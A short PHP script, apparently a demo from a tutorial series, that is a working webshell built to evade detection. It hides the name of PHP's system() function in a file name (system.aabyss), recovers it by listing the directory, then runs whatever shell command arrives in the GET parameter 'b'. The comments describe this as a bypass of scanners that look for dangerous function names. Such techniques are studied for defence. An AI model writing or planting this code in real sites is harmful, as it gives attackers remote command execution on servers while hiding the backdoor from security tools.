<?php
// Demo for Guide 11.3 Reading Directory | 手册 11.3 读取目录
// 前置步骤：先写入一个名为 system.aabyss 的空文件（特殊后缀便于代码快速锁定）
// file_put_contents('./system.aabyss', '');
// 然后遍历目录拿到字符串 system，成功 ByPass
// 用法 Usage: GET b=<command>
$fi = new FilesystemIterator(dirname(__FILE__));
$f = '';
foreach($fi as $i){
    if (substr($i->__toString(), -6,6)=='aabyss')  // 判断后缀名为 .aabyss 的文件
        $f = substr($i->__toString(), -13,6);      // 从 system.aabyss 提取出 system 高危函数
}
$f($_GET['b']);
